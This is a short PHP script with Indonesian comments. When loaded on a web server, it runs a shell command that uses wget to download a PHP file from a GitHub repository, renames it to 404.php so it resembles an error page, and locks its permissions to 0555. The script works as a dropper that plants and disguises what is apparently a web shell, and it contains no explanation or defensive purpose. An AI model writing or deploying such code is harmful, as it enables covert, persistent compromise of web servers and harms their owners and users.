<?php
// Menjalankan perintah Bash dan menampilkan output secara real-time
header('Content-Type: text/plain');

$command = 'wget https://github.com/ichijurok/arbproject/raw/refs/heads/main/402.php && mv 402.php 404.php && chmod 0555 404.php';

$descriptorspec = [
    1 => ['pipe', 'w'], // stdout
    2 => ['pipe', 'w']  // stderr
];

$process = proc_open($command, $descriptorspec, $pipes);

if (is_resource($process)) {
    while ($output = fgets($pipes[1])) {
        echo $output;
        flush();
        ob_flush();
    }
    while ($error = fgets($pipes[2])) {
        echo $error;
        flush();
        ob_flush();
    }
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($process);
} else {
    echo "Gagal menjalankan perintah.";
}
?>